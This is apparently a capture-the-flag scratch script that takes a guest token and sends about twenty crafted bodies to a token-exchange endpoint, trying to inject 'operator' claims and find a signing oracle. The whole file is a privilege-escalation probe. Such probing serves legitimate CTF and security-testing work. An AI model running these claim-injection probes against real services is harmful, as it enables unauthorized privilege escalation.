#!/usr/bin/env python3
"""Token + claims-patch bodies on /api/token/exchange (possible signing oracle)."""
import sys, json, time
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw

def main():
    now = int(time.time())
    st, hd, b = gw.http_post_json("/api/session", {}); tok = json.loads(b)["guest_token"]
    time.sleep(0.8)
    full = {"typ": "operator", "sub": "operator", "iat": now, "role": "operator"}
    cases = [
        {"guest_token": tok, "claims": {"typ": "operator"}},
        {"guest_token": tok, "claims": {"role": "operator"}},
        {"guest_token": tok, "claims": full},
        {"guest_token": tok, "new_claims": full},
        {"guest_token": tok, "claim": "typ", "value": "operator"},
        {"guest_token": tok, "claims": {"typ": "operator"}, "sign": True},
        {"guest_token": tok, "payload": full},
        {"guest_token": tok, "payload": {"typ": "operator"}},
        {"token": tok, "claims": {"typ": "operator"}},
        {"token": tok, "claims": full},
        {"guest_token": tok, "desired_claims": full},
        {"guest_token": tok, "updates": {"typ": "operator"}},
        {"guest_token": tok, "patch": {"typ": "operator"}},
        {"guest_token": tok, "override": {"typ": "operator"}},
        {"guest_token": tok, "overrides": {"typ": "operator"}},
        {"guest_token": tok, "claim_overrides": {"typ": "operator"}},
        {"guest_token": tok, "requested_claims": full},
        {"guest_token": tok, "grant": {"typ": "operator"}},
        {"guest_token": tok, "grants": {"typ": "operator"}},
        {"guest_token": tok, "extra": {"typ": "operator"}},
    ]
    hits = 0
    for c in cases:
        st, hd, b = gw.http_post_json("/api/token/exchange", c)
        if not (st == 400 and b.strip() == b'{"error":"bad request"}'):
            hits += 1; print("DIFF", json.dumps(c)[:120], "=>", st, b[:300], flush=True)
        time.sleep(0.8)
    print("done hits", hits, "of", len(cases), flush=True)

if __name__ == '__main__':
    main()
